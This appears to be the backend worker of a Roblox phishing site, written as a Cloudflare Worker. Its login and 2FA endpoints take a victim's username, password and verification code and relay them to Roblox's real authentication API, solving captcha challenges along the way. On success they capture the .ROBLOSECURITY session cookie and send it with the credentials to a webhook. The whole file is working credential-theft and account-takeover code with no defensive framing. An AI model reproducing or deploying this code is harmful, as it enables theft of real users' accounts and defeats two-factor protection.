// worker.js
import {
  json,
  postCsrf,
  warmSession,
  challenge,
  findCookie,
  ctypeFor,
  sendWebhook,
  solveFunCaptcha,
  absorb,
  BASE,
} from "./functions/api/_shared.js";

export default {
  async fetch(request, env) {
    const { pathname } = new URL(request.url);

    if (pathname === "/api/ping") return json({ ok: true, backend: "live" });
    if (pathname === "/api/login" && request.method === "POST") return login(request);
    if (pathname === "/api/2fa" && request.method === "POST") return twoFa(request);

    return env.ASSETS.fetch(request);
  },
};

async function readJson(res) {
  const raw = await res.text();
  try {
    return JSON.parse(raw);
  } catch {
    return {};
  }
}

async function solveChallenge(ch, jar) {
  const meta = ch.meta || {};
  const blob = meta.dataExchangeBlob || "";
  const unifiedCaptchaId = meta.unifiedCaptchaId || "";

  const token = await solveFunCaptcha(blob);
  if (!token) return null;

  const challengeMetadata = {
    unifiedCaptchaId,
    captchaToken: token,
    actionType: "Login",
  };

  const res = await fetch("https://apis.roblox.com/challenge/v1/continue", {
    method: "POST",
    headers: {
      ...BASE,
      "x-csrf-token": jar.csrf || "",
      cookie: jar.cookie || "",
    },
    body: JSON.stringify({
      challengeId: ch.id,
      challengeMetadata: JSON.stringify(challengeMetadata),
      challengeType: "captcha",
    }),
  });
  absorb(res, jar);

  return { id: ch.id, metadata: challengeMetadata };
}

async function postChallenge(url, payload, jar, solved) {
  const headers = {
    ...BASE,
    "x-csrf-token": jar.csrf || "",
    cookie: jar.cookie || "",
    "rblx-challenge-id": solved.id,
    "rblx-challenge-type": "captcha",
    "rblx-challenge-metadata": btoa(JSON.stringify(solved.metadata)),
  };
  const res = await fetch(url, {
    method: "POST",
    headers,
    body: JSON.stringify(payload),
    redirect: "manual",
  });
  absorb(res, jar);
  return res;
}

async function login(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");

  if (!username || !password)
    return json({ ok: false, error: "Username and password required" });

  const jar = {};
  await warmSession(jar);

  const payload = { ctype: ctypeFor(username), cvalue: username, password };

  let res = await postCsrf("https://auth.roblox.com/v2/login", payload, jar);
  let data = await readJson(res);
  let ch = challenge(res);

  if (ch) {
    const solved = await solveChallenge(ch, jar);
    if (!solved) return json({ challenge: true, type: ch.type });

    res = await postChallenge("https://auth.roblox.com/v2/login", payload, jar, solved);
    data = await readJson(res);
    ch = challenge(res);
  }

  const twoFa = data.twoStepVerificationData;
  const cookie = findCookie(res, ".ROBLOSECURITY");

  if (twoFa && twoFa.ticket)
    return json({
      twoFactor: true,
      ticket: twoFa.ticket,
      mediaType: twoFa.mediaType || "Email",
    });

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, note: "no 2FA" });
    return json({ ok: true });
  }

  if (ch) return json({ challenge: true, type: ch.type });

  return json({
    ok: false,
    error: data.errors?.[0]?.message || "Incorrect username or password.",
  });
}

async function twoFa(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");
  const ticket = String(body.ticket || "");
  const code = String(body.code || "").trim();

  if (!username || !password || !ticket || !code)
    return json({ ok: false, error: "Missing data — log in again." });

  const jar = {};
  await warmSession(jar);

  const res = await postCsrf(
    "https://auth.roblox.com/v2/two-step-verification/login",
    { ctype: ctypeFor(username), cvalue: username, password, code, ticket },
    jar
  );

  const data = await readJson(res);
  const ch = challenge(res);
  const cookie = findCookie(res, ".ROBLOSECURITY");

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, code, note: "passed 2FA" });
    return json({ ok: true });
  }

  if (ch) return json({ challenge: true, type: ch.type });

  return json({ ok: false, error: data.errors?.[0]?.message || "Invalid code." });
}
